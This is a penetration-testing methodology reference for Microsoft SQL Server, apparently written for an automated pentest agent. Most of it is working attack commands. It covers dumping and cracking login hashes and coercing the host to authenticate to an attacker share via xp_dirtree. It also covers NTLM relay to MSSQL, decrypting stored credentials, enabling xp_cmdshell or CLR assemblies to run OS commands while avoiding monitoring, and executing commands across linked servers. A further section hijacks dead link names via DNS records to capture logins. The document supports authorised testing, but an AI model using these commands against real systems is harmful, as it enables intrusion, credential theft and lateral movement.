# Databases — MSSQL

Instance/database enum (PowerUpSQL/SQLRecon), credential/hash extraction, stored credentials (credential objects, Agent proxies, link logins), command execution (xp_cmdshell/CLR/OLE/Agent jobs/external scripts), linked-server crawling, impersonation and trustworthy-database checks.

## MSSQL

### Enumeration

```powershell
Get-SQLInstanceLocal                          # local instance discovery
Get-SQLInstanceDomain -Verbose                # domain-wide via SPN lookup
Get-SQLInstanceDomain | Get-SQLServerInfo -Verbose
Get-SQLInstanceDomain | Get-SQLDatabase -NoDefaults
```
```sql
select suser_sname()                          -- current login
select is_srvrolemember('sysadmin')            -- am I sysadmin?
Select * from sys.server_principals where type_desc != 'SERVER_ROLE'  -- all logins
SELECT name FROM sys.server_principals WHERE IS_SRVROLEMEMBER('sysadmin', name) = 1  -- all sysadmins
```
[PowerUpSQL](https://github.com/NetSPI/PowerUpSQL) and SQLRecon cover the above — table/column/data enumeration follows the same
`Get-SQLTable`/`Get-SQLColumn`/`Get-SQLColumnSampleData` pattern.

### From Linux / through the pod

```bash
mssqlclient.py "$DOMAIN/$USER:$PASSWORD@$TARGET"                 # impacket TDS client (on PATH); -windows-auth for Kerberos/NTLMSSP
nxc mssql $TARGET -u $USER -p $PASSWORD -d $DOMAIN -q 'SELECT @@VERSION'   # queries; -x for OS commands when exec is available
nxc mssql $TARGET --local-auth -u sa -p $PASSWORD --sam           # SAM dump via the SQL service account's OS access
```

**UNC coercion from inside SQL** — a reachable instance makes its *host* authenticate
to a UNC path of your choosing (SMB receiver: 445 booked by number where the victim
reaches the pod directly, else behind the pivot;
`skill_ref('ad-methodology', 'relay-lateral-movement')` § Listener Ports):

```sql
EXEC master.sys.xp_dirtree '\\ATTACKER\share', 1, 1;             -- needs no special role beyond public on many builds
EXEC master.sys.xp_fileexist '\\ATTACKER\share\probe';           -- boolean variant
```

**Relay to MSSQL** — the coerced/machine account's NTLM can be relayed to the MSSQL
service itself; ntlmrelayx's MSSQL attack runs queries as the relayed login (enabling
`xp_cmdshell` when it is sysadmin), but only when given an explicit action (-q/-i);
without one it does nothing:

```bash
ntlmrelayx.py -t mssql://$SQL_TARGET <SMB_RECEIVER> -q 'SELECT @@VERSION'   # 1433/tcp; receiver discipline: ad relay ref § Listener Ports
```
(The SCCM site-database variant of this route is
`skill_ref('sccm-methodology', 'sccm-takeover-elevate')` § Site & Hierarchy Takeover.)

**Check Extended Protection before coercing.** An instance with Extended
Protection `Required` refuses it; `Allowed` refuses a coerced Windows client too, because it sends the binding
fields, and admits only NTLMv1 or a client that sends none; `Off` admits all. With one valid domain account,
`relayinformer` (on the pod's PATH) reads the setting of MSSQL and HTTPS services by watching how each answers
logins with wrong or missing bindings (its `--help` gives the modes).
The result is the precondition, not the finding: the finding is a relay that runs a query.

### Credentials

```sql
-- MSSQL 2005+
SELECT name, password_hash FROM master.sys.sql_logins
SELECT name + '-' + master.sys.fn_varbintohexstr(password_hash) from master.sys.sql_logins
```
Crack with hashcat mode 1731 (2012/2014) or 132 (2005). Credentials stored
*inside* the instance (server credentials, Agent proxies, linked-server
logins) are the next section.

### Stored credentials (credential objects, Agent proxies, link logins)

**When**: sysadmin on the instance, a login that can reach it
(`SELECT * FROM sys.server_permissions WHERE permission_name='IMPERSONATE'`,
then `EXECUTE AS LOGIN = '<login>'` and re-check `IS_SRVROLEMEMBER('sysadmin')`),
or OS access as the SQL Server service account / local admin on the host.

```sql
SELECT name, credential_identity FROM sys.credentials       -- Windows account each credential holds
SELECT p.name, c.credential_identity, p.enabled FROM msdb.dbo.sysproxies p JOIN sys.credentials c ON c.credential_id=p.credential_id
SELECT * FROM msdb.dbo.sysproxylogin                         -- who may use which proxy
SELECT * FROM msdb.dbo.sysproxysubsystem                     -- which subsystems each proxy is granted
SELECT s.name, l.remote_name, l.uses_self_credential FROM sys.servers s JOIN sys.linked_logins l ON l.server_id=s.server_id WHERE l.local_principal_id=0 OR l.remote_name IS NOT NULL
SELECT j.name, SUSER_SNAME(j.owner_sid) owner, j.enabled FROM msdb.dbo.sysjobs j
```
`sys.credentials` needs VIEW ANY DEFINITION or ALTER ANY CREDENTIAL. A
credential identity that is a domain/local account is a lead even before the
secret is recovered.

**Use a proxy without decrypting it** — a job step under the proxy runs as its
Windows account (state change: `rules/core.md` §2, register the job as a fixture first):
```sql
EXEC msdb.dbo.sp_add_job @job_name='<fixture>';
EXEC msdb.dbo.sp_add_jobstep @job_name='<fixture>', @step_name='s1', @subsystem='CmdExec', @command='whoami', @proxy_name='<proxy>';
EXEC msdb.dbo.sp_add_jobserver @job_name='<fixture>';
EXEC msdb.dbo.sp_start_job @job_name='<fixture>';
SELECT step_id, run_status, message FROM msdb.dbo.sysjobhistory WHERE job_id=(SELECT job_id FROM msdb.dbo.sysjobs WHERE name='<fixture>')
```
Subsystem `PowerShell` works the same. A step that fails or never starts:
SQL Server Agent not running (`xp_servicecontrol 'querystate','SQLSERVERAGENT'`),
the proxy not granted the subsystem (`sysproxysubsystem`), a non-sysadmin job
owner not listed in `sysproxylogin`, the proxy disabled. Read the outcome in
`sysjobhistory.message` and the Agent log. Drop the job afterwards (`sp_delete_job`).

**Decrypt the stored secret** — needs sysadmin, a Dedicated Admin Connection
(`sqlcmd -S admin:<host>\<instance>`; sysadmin only), and local admin or the
service account on the host (the service master key is DPAPI-protected, its
entropy sits in the instance's registry key):
```powershell
Import-Module .\Get-MSSQLCredentialPasswords.psm1; Get-MSSQLCredentialPasswords   # server credentials + proxies' secrets
Import-Module .\Get-MSSQLLinkPasswords.psm1; Get-MSSQLLinkPasswords                # linked-server login passwords
```
Both are NetSPI `Powershell-Modules` scripts for the target, not pod tools: fetch into `/workspace`, read, and serve from a booked `http` port where scope allows; otherwise hand back the module as the missing prerequisite.
**Pitfall**: the credential script measures the ciphertext with `LEN()`; a
secret whose ciphertext ends in zero bytes is cut short and the recovered
password is wrong. Recognise it: the password is refused although a job
under that credential demonstrably runs. Re-measure with `DATALENGTH()` in the
`substring(...)` length arguments and retry.

Record a recovered credential by reference with `record_cred`, never in
plaintext in a note or hand-back (`rules/core.md` §7, §8). What the account gives
next: a Backup Operators member → hive save and offline extraction
(`skill_ref('windows-host-methodology', 'windows-cred-stores')` Credential Harvesting); WinRM/SMB logon, reuse on
sibling hosts → `references/remote-access.md`, `references/credential-reuse.md`.

### Command execution

| Method | Requirement | Runs as |
|---|---|---|
| `xp_cmdshell` | sysadmin (or explicit grant); disabled by default since SQL 2005 | SQL Server service account |
| Extended stored procedure (custom `.dll`) | sysadmin | SQL Server service account |
| CLR assembly | sysadmin + `CREATE`/`ALTER ASSEMBLY` | SQL Server service account |
| OLE Automation | sysadmin; disabled by default | SQL Server service account |
| SQL Agent Job | sysadmin or SQLAgent*Role | Agent service account, or configured proxy |
| External script (Python/R) | Advanced Analytics Extensions installed + enabled | External script runtime account |

```sql
-- xp_cmdshell (re-enable if disabled, then use)
EXEC sp_configure 'show advanced options',1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';

-- CLR assembly (sysadmin, bypasses xp_cmdshell being locked down/monitored)
EXEC sp_configure 'clr enabled',1; RECONFIGURE;
EXEC sys.sp_add_trusted_assembly 0x[SHA512], N'assembly';
CREATE ASSEMBLY my_assembly FROM 'c:\temp\cmd_exec.dll' WITH PERMISSION_SET = UNSAFE;
CREATE PROCEDURE [dbo].[cmd_exec] @c NVARCHAR(4000) AS EXTERNAL NAME [my_assembly].[StoredProcedures].[cmd_exec];
EXEC cmd_exec 'whoami';
```
PowerUpSQL's `Invoke-SQLOSCmd`/`Invoke-SQLOSCmdCLR`/`Invoke-SQLOSCmdOle`/
`Invoke-SQLOSCmdAgentJob`/`Invoke-SQLOSCmdPython`/`Invoke-SQLOSCmdR`
automate each path above respectively. Prefer CLR/Agent-Job methods when
`xp_cmdshell` is specifically monitored/alerted on.

### Linked servers (also feeds the `references/pivot-*` / `references/credential-reuse.md` references)

Linked servers let a query on one instance execute against another — a direct pivot path when the link runs with elevated/stored credentials:

```sql
select * from master..sysservers                          -- find configured links
select * from openquery("linkedserver", 'select @@version')  -- query through a link
-- chain through multiple hops
select version from openquery("link1",'select version from openquery("link2","select @@version as version")')

-- enable RPC on the link, then get command execution on the linked instance
EXEC sp_serveroption 'linkedserver', 'rpc', 'true';
EXEC sp_serveroption 'linkedserver', 'rpc out', 'true';
EXECUTE('exec xp_cmdshell whoami') AT linkedserver
```
`Get-SQLServerLinkCrawl` (PowerUpSQL) automates crawling a chain of links
to map how far a single compromised instance actually reaches.

#### A link whose host name does not resolve

**Assumption:** a broken link is dead. The instance keeps the link's login and connects to the name
on every use; whoever can create that DNS record receives the login.

**Signal:** a linked server whose `data_source` has no address record, in an AD zone where domain users may
create records (the default):
`SELECT name, data_source, provider FROM sys.servers WHERE is_linked = 1`, and `sys.linked_logins` for stored
`remote_name` versus `uses_self_credential`.

**Test** (the record is a registered fixture, `state-change`; using a
captured login is `cred-use`; anything else that still uses the name also reaches you while the record stands,
so remove it once one login has arrived):

```bash
/opt/tools/krbrelayx/venv/bin/python3 /opt/tools/krbrelayx/dnstool.py -u "$DOMAIN\\$USER" -p "$PASSWORD" --action add --record <HOST> --data <LISTENER_IP> <DC_IP>
# Responder's MSSQL listener on the booked 1433, other servers off; then trigger the link:
#   SELECT * FROM OPENQUERY([<link>], 'SELECT 1')     (or wait for the job that uses it)
# undo: deletes the node the add created (`remove` only tombstones it); if the add said "Adding extra record",
# the node was there before: use --action remove --data <LISTENER_IP> instead
/opt/tools/krbrelayx/venv/bin/python3 /opt/tools/krbrelayx/dnstool.py -u "$DOMAIN\\$USER" -p "$PASSWORD" --action ldapdelete --record <HOST> <DC_IP>
```

**Proof:** the listener logs the link's stored SQL login and its password.

**Not it:** the name resolves (a wildcard record included); the link has no stored login and uses the caller's
own identity; the provider encrypts and validates the server certificate, the default of OLE DB Driver 19, which
`MSOLEDBSQL` means from SQL Server 2025 and not before.

**Siblings:** any stored connection string, ODBC source or job that still points at a dead host name.

### Audit checks (impersonation / trust)

```sql
SELECT SYSTEM_USER
SELECT IS_SRVROLEMEMBER('sysadmin')
EXECUTE AS LOGIN = 'sa'                    -- impersonate if granted
SELECT IS_SRVROLEMEMBER('sysadmin')        -- re-check after impersonation
```
```sql
-- trustworthy databases (TRUSTWORTHY ON + db_owner can escalate to instance-level sysadmin)
SELECT name, SUSER_NAME(owner_sid) AS owner, is_trustworthy_on FROM sys.databases
```

## Next steps

Command execution won on a database service hands off to
`skill_ref('windows-host-methodology', 'windows-privesc')`/`skill_ref('linux-host-methodology', 'linux-privesc')` for local escalation, or
`references/pivot-ligolo-chisel.md` for pivoting onward. Looted credentials/hashes
feed `ad-methodology` (`skill_ref('ad-methodology', 'credential-access')`) in a domain context or get reused across hosts.
MSSQL linked-server crawling and trusted-database chains are frequently the
fastest lateral path. See
`internal-methodology` for overall sequencing.
